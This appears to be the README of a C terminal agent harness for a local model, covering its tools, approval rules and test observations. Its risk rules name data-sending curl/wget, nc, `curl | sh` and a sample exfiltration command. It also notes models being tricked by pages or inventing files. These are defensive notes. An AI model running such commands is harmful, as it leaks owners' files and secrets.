# agentc — native C agent harness (M1 built 2026-11-02)

> Public copy (2026-12-05). Voice mode (`--voice`) expects local STT/TTS servers on :8102/:8103 that are not part of this
> repository; the default voice persona is a neutral example you can replace in the prompt file.

Terminal agent over any OpenAI-compatible model. Default: LFM2.5-8B-A1B on the G6 NPU (llama-server-g6npu,
128k context, turbo3 KV), started on demand and stopped on exit. ~1,250 lines of C (+ vendored cJSON); links libcurl
and libreadline. Design and later milestones: DESIGN.md.

```
agentc                      chat (home-screen icon: ~/.shortcuts/"LFM2.5 Agent")
agentc -p "prompt" [--yes]  one-shot
agentc -c                   continue the last conversation
agentc -m NAME              use another model from config.json (any OpenAI-compatible endpoint, optional proxy)
agentc --think minimal      thinking level: none|minimal|low|medium|high (server budget 0/64/256/1024/unlimited)
agentc --skill NAME         add ~/.agentc/skills/NAME.md to the system prompt
```
In the chat: `/think /model /context /compact /clear /skill /system /yes /quit`; Ctrl-C stops a reply or a running
command; a line ending in `\` continues on the next line.

## Files (`~/.agentc`, AGENTC_HOME overrides)
- `config.json`: models (url, model, ctx, proxy, api_key_env, launch, launch_root, min_mb), default model, think,
  compact_at, max_rounds, shell_timeout, tool_output_max. Written with defaults on first run.
- `system.md`: the system prompt (edit freely). Skills in `skills/*.md` are listed in the prompt by first line; the
  model reads the file when a task needs it. Date and working directory are appended.
- `sessions/<stamp>.json` (whole conversation, rewritten each turn), `memory/<date>.md` + `rag/memory.idx` (g6rag),
  `history` (readline), `server.log` (local model output).

## Tools and approvals (owner's policy, 2026-11-02)
run_shell (bash, as the owner's Termux user), read_file (offset/limit), write_file, edit_file (one exact match), remember
(memory/<date>.md, re-indexed with g6rag on the NPU), recall (own memory + fleet notes index).
- **Workspace** `~/agents/agentc/workspace` (config `workspace`): shell commands start there and the directory persists
  between calls like a terminal (agentc records `pwd` after each command; the tool result carries `cwd` when it changes).
  Relative file-tool paths resolve against that directory. The system prompt's `{workspace}` is replaced with the path.
- **No prompt** for reading, listing, checking, or anything inside the workspace. **Prompt `[y]es / [n]o (Enter) / [a]ll`**
  only when a command could destroy or change something outside it. risk.c (a small shell lexer: pipelines, ; && ||,
  subshells, $(...)/backticks recursed, heredocs, cd tracking, ~/$HOME expansion) flags: deleting/moving/chmod/sed -i/
  truncating outside the workspace, redirects or cp/tee/curl -o/dd over existing files outside it (or into /sys, /proc,
  /dev), su/sudo, package installs/upgrades, git push / history-discarding git outside the workspace, gh writes, curl/wget
  sending data, ssh/nc/scp, kill/reboot/settings put/pm uninstall/am (except start)/input, termux-sms-send/telephony-call/
  wallpaper/share, tar/unzip extraction outside, make install, `curl | sh`, and python/node/perl code (inline, heredoc or
  script file, including one written by a heredoc earlier in the same line) that calls delete/rename/system/subprocess APIs.
  Unresolvable targets ($VAR, xargs input, a cd it can't follow) count as outside. Unknown programs run without asking.
  write_file asks only to overwrite an existing file outside the workspace; edit_file only outside it. New files in places that start by
  themselves (`~/.bashrc`, `~/.termux/boot`, `~/.curlrc`, `bin`) ask too. Unit test: `make test` (162 cases).
- **Data does not leave unasked** (2026-12-23; before, `curl "https://site/?d=$(cat file)"` ran without a question). A network command asks when any
  part of it comes from `$(...)`, backticks, a variable or piped text, and when it sends a file or takes options from one. Code that uses the network
  asks. Once text from outside was read (a web page, a file outside the workspace, messages), every new site asks as well, until `/clear`: `[s]` allows
  that site for the session; there is no "all" for these questions. `127.0.0.1` and `localhost` never ask.
- These rules catch mistakes and a model that was tricked by a page. They are not a sandbox: programs the agent did not write run unchecked, and
  `/yes`, `--yes` or `[a]ll` switch every question off. Keep them off when the agent reads things you do not trust.
- A declined (or un-askable) tool ends the turn. An exact repeat of an earlier call in the same turn is not run (the model is
  told to change approach); after 2 repeats or 10 rounds agentc asks once more without tools for a final answer. Stray
  `<think>`/`</think>` and text-form `<|tool_call_start|>...` are removed from display and history.
- Children get only fds 0-2 (close_range). Output to the model: 6000 chars (tool_output_max); 12-line preview to the human.

## Local model lifecycle (local.c)
If the endpoint answers (e.g. the runit service is up), agentc attaches and leaves it alone. Otherwise, for a model with
`launch`: take `~/agents/tmp/heavy.lock`, wait for MemAvailable >= min_mb, start the launcher through `su 0 -c` inside a
root watchdog shell, wait for `/v1/models`. The watchdog kills the server when agentc exits for any reason (verified with
kill), when agentc writes `server.stop`, or when MemAvailable < 1200 MB.

## Measured (2026-11-02, LFM2.5 NPU)
- Load 17–22 s. System prompt + 6 tool schemas = 588 tokens; prefill 245 t/s cold; decode 9–15 t/s (lower in later runs
  of the same session; not profiled). Follow-up turns reuse the cached prefix (584 of 655 tokens on the 2nd request).
- Tool calls arrive in standard OpenAI form (the fork's LFM2.5 parser). Verified: battery via termux-battery-status,
  df, head, write_file, remember/recall across /clear, -c continue (27 messages), Ctrl-C mid-reply, decline.
- **Server quirk:** llama-server's streamed tool-call parser fails with `Invalid diff` when arguments contain nested
  quotes/escapes (awk, printf). agentc retries that request with `stream:false` (one-shot parse works; verified twice).
  Server-side fix (not done yet): make the LFM2.5 parser hold partial arguments until they are complete.
- **History poisoning:** the model can put raw newlines inside JSON argument strings; the server's template re-parses
  history arguments strictly, so leaving one in the history made every later request HTTP 500. agentc re-encodes all
  arguments through cJSON before storing them, and drops the whole turn on any server error.
- **Owner session 2026-11-02 ("whats in my download folder"):** model guessed /data/data/com.termux/files/download and
  re-ran it 5x. Fixed in the harness: "Where things are" block at the top of the prompt, repeat guard, final answer.
  Afterwards it found /storage/emulated/0/Download first try (4/4) but at `none` often kept exploring other folders.
- **Thinking none vs minimal (1-2 runs each, observations):** download folder: none explored 10 rounds / minimal answered
  after one ls. Strawberry: none tool spree (3/3) / minimal answered directly (2/2). "Build hello world": none acted 2/2
  (once in ~ before the workspace rule) / minimal 1/2 (once printed fake tool markup). Default stays none.
- **Decode slows with context:** 13-15 t/s at ~1k tokens, ~8 at 1.5k later in a hot session, 5-6 at 4-8k. Big tool outputs
  make every later token slower. Not profiled yet (CPU turbo3 attention at -t 2 is the first suspect).
- **Model behavior (observations on this model, not limits):** with thinking `none`, LFM2.5 reaches for tools on some
  knowledge questions (strawberry: invented a file, 10 rounds, before decline-ends-turn). With `minimal` (64-token
  budget) or `low` it answered strawberry/capital/15%-of-80 directly and still used tools for battery/storage. Default stays
  `none` (owner prefers fast); `/think minimal` is the fix when it over-uses tools. It sometimes repeats tool output verbatim.

- **Not tested yet:** compaction (needs ~96k tokens of context), remote models through a proxy, /skill, a real tty
  session (approval prompt, Ctrl-C at the prompt) — all tests so far piped stdin.

## Next (DESIGN.md milestones)
- M2 in-process llama (libllama + g6npu, prefix state cache, idle unload); M3 scheduler/Telegram; M4 MCP client
  (android, g6rag) + phone-UI skill; M5 litertlm backend + server mode.
- Server patch for the streaming `Invalid diff`; profile the decode drop (9 vs 15 t/s).
